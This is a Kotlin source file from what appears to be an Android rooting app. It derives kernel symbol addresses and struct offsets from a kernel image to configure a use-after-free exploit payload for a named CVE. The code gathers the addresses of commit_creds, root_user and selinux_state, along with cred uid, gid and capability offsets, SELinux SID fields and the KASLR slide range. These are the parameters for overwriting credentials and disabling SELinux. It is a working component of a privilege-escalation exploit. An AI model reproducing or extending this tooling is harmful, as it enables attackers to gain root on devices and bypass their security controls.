package com.uarelevate.app.boot

/**
 * Turns a kernel image the user selected by hand into the `key=value` file the
 * CVE-2026-143204 UAR payload reads at start-up.
 *
 * Symbols come from the image's kallsyms tables, struct offsets from its `.BTF`
 * blob. Everything the exploit fixes by design (message layout, the fake object
 * offset, the init credential's security blob) cannot be derived here; those
 * keys stay missing and are reported, because the payload refuses to run with a
 * zero value instead of guessing a layout it would only corrupt.
 */
internal object UarParams {
    data class Built(
        val release: String?,
        val conf: String,
        val filled: Int,
        val missing: List<String>,
        val values: Map<String, Long> = emptyMap(),
    )

    /**
     * Applies `KEY=0x...` lines the user typed by hand. Later lines win, unknown
     * keys are kept (the payload ignores what it does not know), so a value that
     * cannot be derived from the image can still be supplied from a BTF dump or
     * from another tool.
     */
    fun override(base: Built, text: String): Built {
        val values = LinkedHashMap(base.values)
        val missing = ArrayList(base.missing)
        text.lineSequence().forEach { raw ->
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#") || !line.contains('=')) return@forEach
            val key = line.substringBefore('=').trim()
            val value = line.substringAfter('=').trim()
            val parsed = value.toULongOrNull(16)?.toLong()
                ?: value.toLongOrNull()
                ?: return@forEach
            values[key] = parsed
            missing.removeAll { it.startsWith("$key ") || it == key }
        }
        return base.copy(conf = render(base.release, values, missing), filled = values.size,
            missing = missing, values = values)
    }

    private fun render(release: String?, values: Map<String, Long>, missing: List<String>): String =
        buildString {
            appendLine("# CVE-2026-143204 UAR target parameters")
            appendLine("# kernel: ${release ?: "unknown"}")
            values.forEach { (key, value) -> appendLine("$key=0x${value.toULong().toString(16)}") }
            missing.forEach { appendLine("# missing: $it") }
        }

    private const val KERNEL_TAG = 0xffffL
    private const val KASLR_ALIGN = 0x200000L
    private const val KASLR_MAX_SLIDE = 0x40000000L
    private const val CAP_FULLSET = 0x1ffffffffffL

    fun build(kernel: ByteArray, release: String?, onLog: (String) -> Unit): Built {
        val values = LinkedHashMap<String, Long>()
        val missing = ArrayList<String>()

        values["UAR_TARGET_CPUS"] = 4L
        values["UAR_KERNEL_TAG"] = KERNEL_TAG
        values["UAR_KASLR_ALIGN"] = KASLR_ALIGN
        values["UAR_KASLR_MAX_SLIDE"] = KASLR_MAX_SLIDE
        values["UAR_CAP_FULLSET"] = CAP_FULLSET

        val syms = HashMap<String, Long>(1 shl 18)
        runCatching {
            val parser = KallsymsParser(kernel, onLog)
            parser.parse()
            syms.putAll(parser.syms)
        }.onFailure { onLog("[!] kallsyms: ${it.message}") }
        onLog("[*] kallsyms symbols: ${syms.size}")

        fun symbol(macro: String, name: String) {
            val value = syms[name]
            if (value == null) missing.add("$macro ($name not in kallsyms)")
            else values[macro] = value
        }

        symbol("UAR_STOCK_ANON_PIPE_BUF_OPS", "anon_pipe_buf_ops")
        symbol("UAR_STOCK_COMMIT_CREDS", "commit_creds")
        symbol("UAR_STOCK_NFULNL_LOGGER", "nfulnl_logger")
        symbol("UAR_STOCK_ROOT_USER", "root_user")
        symbol("UAR_STOCK_INIT_USER_NS", "init_user_ns")
        symbol("UAR_STOCK_INIT_UCOUNTS", "init_ucounts")
        symbol("UAR_STOCK_INIT_GROUPS", "init_groups")
        symbol("UAR_STOCK_SELINUX_STATE", "selinux_state")

        val stext = syms["_stext"]
        val nfulnl = syms["nfulnl_logger"]
        if (stext != null && nfulnl != null) {
            values["UAR_NFULNL_LOGGER_IMAGE_OFF"] = nfulnl - stext
        } else {
            missing.add("UAR_NFULNL_LOGGER_IMAGE_OFF (_stext or nfulnl_logger absent)")
        }
        missing.add("UAR_STOCK_SECURITY (init credential security blob: not a symbol)")

        val structs = HashMap<String, BtfParser.StructInfo>()
        listOf("sk_buff", "cred", "task_security_struct", "msg_msg", "selinux_state")
            .forEach { name ->
                val info = runCatching {
                    BtfParser(kernel).findStructs(setOf(name))?.get(name)
                }.getOrNull()
                if (info != null) structs[name] = info else missing.add("BTF struct $name not found")
            }

        /** First matching member name wins; kernels rename a few of these. */
        fun member(macro: String, struct: String, vararg fields: String) {
            val members = structs[struct]?.members
            val hit = fields.firstOrNull { members?.containsKey(it) == true }
            if (hit == null) missing.add("$macro ($struct.${fields.joinToString("/")})")
            else values[macro] = members!![hit]!!.toLong()
        }

        member("UAR_OFF_SKB_DESTRUCTOR", "sk_buff", "destructor")
        member("UAR_OFF_SKB_SK", "sk_buff", "sk")
        member("UAR_OFF_SKB_HEAD", "sk_buff", "head")
        member("UAR_OFF_SKB_DATA", "sk_buff", "data")
        member("UAR_OFF_SKB_TRUESIZE", "sk_buff", "truesize")
        member("UAR_OFF_SKB_USERS", "sk_buff", "users", "_users")

        member("UAR_OFF_CRED_USAGE", "cred", "usage")
        member("UAR_OFF_CRED_UID", "cred", "uid")
        member("UAR_OFF_CRED_GID", "cred", "gid")
        member("UAR_OFF_CRED_EUID", "cred", "euid")
        member("UAR_OFF_CRED_EGID", "cred", "egid")
        member("UAR_OFF_CRED_FSUID", "cred", "fsuid")
        member("UAR_OFF_CRED_FSGID", "cred", "fsgid")
        member("UAR_OFF_CRED_CAP_INH", "cred", "cap_inheritable")
        member("UAR_OFF_CRED_CAP_PRM", "cred", "cap_permitted")
        member("UAR_OFF_CRED_CAP_EFF", "cred", "cap_effective")
        member("UAR_OFF_CRED_CAP_BSET", "cred", "cap_bset")
        member("UAR_OFF_CRED_SECURITY", "cred", "security")
        member("UAR_OFF_CRED_USER", "cred", "user")
        member("UAR_OFF_CRED_USER_NS", "cred", "user_ns")
        member("UAR_OFF_CRED_UCOUNTS", "cred", "ucounts")
        member("UAR_OFF_CRED_GROUP_INFO", "cred", "group_info")

        structs["cred"]?.let { values["UAR_SIZEOF_CRED"] = it.size.toLong() }

        member("UAR_OFF_SELINUX_SID", "task_security_struct", "sid")
        member("UAR_OFF_SELINUX_OSID", "task_security_struct", "osid")
        member("UAR_OFF_SELINUX_EXEC_SID", "task_security_struct", "exec_sid")
        structs["task_security_struct"]?.let {
            values["UAR_SIZEOF_TASK_SECURITY"] = it.size.toLong()
        }
        member("UAR_OFF_SELINUX_ENFORCING", "selinux_state", "enforcing")
        values["UAR_SELINUX_SID_KERNEL"] = 1L

        member("UAR_MSG_MSG_TYPE_OFFSET", "msg_msg", "m_type")
        structs["msg_msg"]?.let { values["UAR_MSG_MSG_HEADER"] = it.size.toLong() }

        missing.add("UAR_SKB_FCLONE_BYTES (sk_buff_fclone layout not exported by BTF)")
        missing.add("UAR_FAKE_OBJECT_OFFSET (payload layout choice)")
        missing.add("UAR_MSG_SID_PATCH_OFF (payload layout choice)")
        missing.add("UAR_MSG_SID_TARGET_OFF (payload layout choice)")

        // Diagnostics: what the image's BTF really exposes. Without this a member
        // that lives under another name just looks like a parser failure.
        structs.forEach { (name, info) ->
            onLog("[btf] $name size=0x${info.size.toString(16)} members=${info.members.size}")
            onLog("[btf]   ${info.members.keys.joinToString(",")}")
        }

        val conf = render(release, values, missing)
        onLog("[*] parameters filled: ${values.size}, unresolved: ${missing.size}")
        return Built(release, conf, values.size, missing, values)
    }
}
